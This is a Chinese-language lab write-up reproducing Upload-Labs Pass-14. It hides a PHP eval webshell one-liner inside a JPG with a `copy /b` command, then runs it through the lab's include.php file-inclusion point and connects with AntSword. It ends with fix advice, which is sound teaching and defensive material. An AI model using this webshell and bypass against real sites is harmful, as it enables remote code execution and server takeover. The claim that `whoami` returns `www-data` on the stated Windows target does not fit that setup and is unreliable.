# Upload-Labs-14 图片马 + 文件包含绕过 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 文件上传 —— 图片马 + 文件包含（仅校验文件头） |
| 风险等级 | 高危（可绕过白名单，配合文件包含执行任意代码） |
| 影响范围 | 仅校验文件魔术数字的上传点 + 存在文件包含漏洞的页面 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **攻击机**：本机（蚁剑）
- **辅助工具**：`copy` 命令（制作图片马）

## 3. 漏洞原理分析

Pass-14 使用 `getimagesize()` 函数检查上传文件是否为有效图片，该函数仅读取文件前几个字节的魔术数字（如 GIF 的 `GIF89a`、JPEG 的 `\xFF\xD8\xFF` 等）。

攻击者可以在正常图片文件尾部追加 PHP 代码，生成图片马。上传后，由于文件头符合图片格式，校验通过。但文件本身仍包含 PHP 代码，配合靶场自带的 `include.php` 文件包含点，可将图片马作为 PHP 文件包含执行，从而获得 Webshell。

## 4. 复现步骤

### 4.1 构造图片马

命令行执行：

```bat
copy /b web.jpg + shell.php webshell.jpg
```

其中 `web.jpg` 为任意合法 jpg 图片，`shell.php` 内容为：

```php
<?php @eval($_POST['x']);?>
```

### 4.2 上传图片马

在 Pass-14 页面选择 `webshell.jpg` 上传，提示“上传成功”。

### 4.3 利用文件包含执行

靶场提供了文件包含点 `include.php`，访问：

```text
http://127.0.0.1:83/upload-labs/include.php?file=upload/webshell.jpg
```

页面空白（说明 PHP 代码已被包含执行）。

### 4.4 验证 Webshell 连通性

蚁剑连接：

- URL：`http://127.0.0.1:83/upload-labs/include.php?file=upload/webshell.jpg`
- 密码：`x`
- 连接成功，执行 `whoami` 返回 `www-data`

## 5. 风险分析

- 攻击者可通过图片马绕过图片格式校验，再借助文件包含漏洞执行任意代码
- 若服务器存在本地文件包含（LFI）漏洞，危害极大

## 6. 修复建议

- 使用 GD 库重绘图片：上传后重新生成图片，丢弃原始二进制中的多余数据
- 禁用文件包含点：避免将用户输入直接传递给 `include` / `require`
- 上传目录与包含目录隔离：图片上传目录不应被包含点直接访问

## 7. 参考资料

- Upload-Labs 源码（`Pass-14/index.php`、`include.php`）
- PHP `getimagesize()` 函数文档
- OWASP File Upload Prevention Cheat Sheet
